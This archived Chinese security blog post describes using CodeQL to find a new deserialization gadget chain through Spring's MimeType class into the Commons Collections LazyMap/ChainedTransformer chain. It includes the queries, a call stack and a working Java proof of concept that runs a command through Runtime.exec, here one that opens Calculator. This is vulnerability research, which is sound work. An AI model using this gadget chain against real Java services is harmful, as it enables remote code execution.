---
title: Spring新入口类触发CC链
author: Jasper_sec
blog_name: Jasper_sec
blog_url: https://jaspersec.top/
source_url: https://jaspersec.top/posts/3519640587.html
published_at: '2024-04-18'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- CC
- 反序列化
- codeql
- 代码审计
summary: 前言文章首发于先知社区使用CodeQL在Spring组件里找到新的入口类MimeType，能够触发到LazyMap#get，进而触发CC链简单记录了一下使用codeql挖链子的工作流程，本机环境和依赖： jdk 17.0.11
  SpringBoot 3.1.10 CC 3.2.1 codeql cli 2.17.0 C...
license: 版权归原作者所有
content_hash: sha256:769fa0dc64114c4e8e629c7bc44a9eef3fea34d4cfb5eeea418e212e01929751
---

> **原文标题**：Spring新入口类触发CC链
> **作者 / 博客**：Jasper_sec（[Jasper_sec](https://jaspersec.top/)）
> **原文链接**：<https://jaspersec.top/posts/3519640587.html>
> **发布日期**：2024-04-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

文章首发于先知社区
使用CodeQL在Spring组件里找到新的入口类MimeType，能够触发到LazyMap#get，进而触发CC链
简单记录了一下使用codeql挖链子的工作流程，本机环境和依赖：

- jdk 17.0.11
- SpringBoot 3.1.10
- CC 3.2.1
- codeql cli 2.17.0

# CodeQL起手式

官方文档推荐使用vscode extension来搭建CodeQL环境，简单来说就是下面三个步骤：

- 下载CodeQL CLI命令行工具，配置好终端环境变量
- vscode安装CodeQL插件，配置好CodeQL CLI的路径
- 下载vscode-codeql-starter工作空间搭好框架，下一步是导入数据库，随便找一个项目java-sec-code，创建数据库命令的命令：

```shell
codeql database create /Users/jasper/Documents/Security/tools/CodeQL/databases/java-sec-code-database --language=java --source-root=/Users/jasper/Documents/Security/java/java-sec-code --command="mvn clean package"
```

点侧栏点CodeQL插件，选Java、导入数据库、运行example.ql，能正常运行输出结果，说明环境正常，开挖

![image.png](./images/01.webp)

# 编写查询

CodeQL基础语法网上很多文章，基本是对着文档翻译的，可以直接从[写查询语句](https://codeql.github.com/docs/writing-codeql-queries/)开始往下看，不多赘述
下面写一下找链子的流程，首先分析目标：找一个新的入口类，经过调用，能够触发到LazyMap#get
那么显然source就是readObject方法，在类中定义成员谓词写限定条件

```sql
// Source
class ReadObjectMethod extends Method {
    ReadObjectMethod(){
        this.getDeclaringType() instanceof Serializable and
        this.isPrivate() and
        this.hasName("readObject") and
        this.getReturnType() instanceof VoidType
    }
}
```

然后再写sink点的限定条件，直接指定LazyMap全类名的get方法即可

```sql
// Sink
class LazyMapGetMethod extends Method {
    LazyMapGetMethod() {
        this.getDeclaringType() instanceof Serializable and
        this.isPublic() and
        this.getReturnType() instanceof TypeObject and
        this.hasName("get") and
        this.getDeclaringType().hasQualifiedName("org.apache.commons.collections.map","LazyMap")
    }
}
```

运行一下有45条结果，可以看到光MimeType就有几条路径可以调到LazyMap#get，随便找一条验证一下即可

![image.png](./images/02.webp)

实际上，直接把sink点定到transform也可以找到这条链子，它是可以直接打到ChainedTransformer#transfrom的

![image.png](./images/03.webp)

# 链子分析和验证

以找到的最简单的路径为例，通过MimeType入口类触发getParameter到LazyMap#get，调用链如下：

![image.png](./images/04.webp)

然后拼上CC1-LazyMap后半段，验证链子是否有效，函数调用栈如下：

```sql
transform:120, InvokerTransformer (org.apache.commons.collections.functors)
transform:123, ChainedTransformer (org.apache.commons.collections.functors)
get:158, LazyMap (org.apache.commons.collections.map)
getParameter:328, MimeType (org.springframework.util)
readObject:677, MimeType (org.springframework.util)
invoke0:-1, NativeMethodAccessorImpl (jdk.internal.reflect)
invoke:77, NativeMethodAccessorImpl (jdk.internal.reflect)
invoke:43, DelegatingMethodAccessorImpl (jdk.internal.reflect)
invoke:568, Method (java.lang.reflect)
invokeReadObject:1104, ObjectStreamClass (java.io)
readSerialData:2434, ObjectInputStream (java.io)
readOrdinaryObject:2268, ObjectInputStream (java.io)
readObject0:1744, ObjectInputStream (java.io)
readObject:514, ObjectInputStream (java.io)
readObject:472, ObjectInputStream (java.io)
unserializeBase64:38, SerializeUtils (utils)
main:34, Test (Test)
```

MimeType#readObject会调用this.getParameter(“charset”)

![image.png](./images/05.webp)

getParameter会调用this.parameters.get(“chatset”)

![image.png](./images/06.webp)

parameters正好是Map类型的，我们用反射把变量设置成LazyMap对象即可

需要注意的是，jdk17中反射修改变量会存在权限问题，所以这里使用unsafe修改parameters变量

![image.png](./images/07.webp)

![image.png](./images/08.webp)

Poc如下：

```sql
// Test.java
package Test;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.LazyMap;
import org.springframework.util.MimeType;
import sun.misc.Unsafe;
import java.lang.reflect.Field;
import java.util.*;

import utils.*;

public class Test {
    public static void main(String[] args) throws Exception {

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec", new Class[]{String.class},new Object[]{"open -a Calculator"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap map = new HashMap();
        Map map1 = LazyMap.decorate(map, chainedTransformer);

        Field field = Unsafe.class.getDeclaredField("theUnsafe");
        field.setAccessible(true);
        Unsafe unsafe = (Unsafe)field.get((Object)null);
        MimeType mimeType = (MimeType) unsafe.allocateInstance(MimeType.class);
        unsafe.putObject(mimeType,unsafe.objectFieldOffset(MimeType.class.getDeclaredField("parameters")),map1);

        String pld =  SerializeUtils.serializeBase64(mimeType);
        SerializeUtils.unserializeBase64(pld);
    }
}
```

![image.png](./images/09.webp)
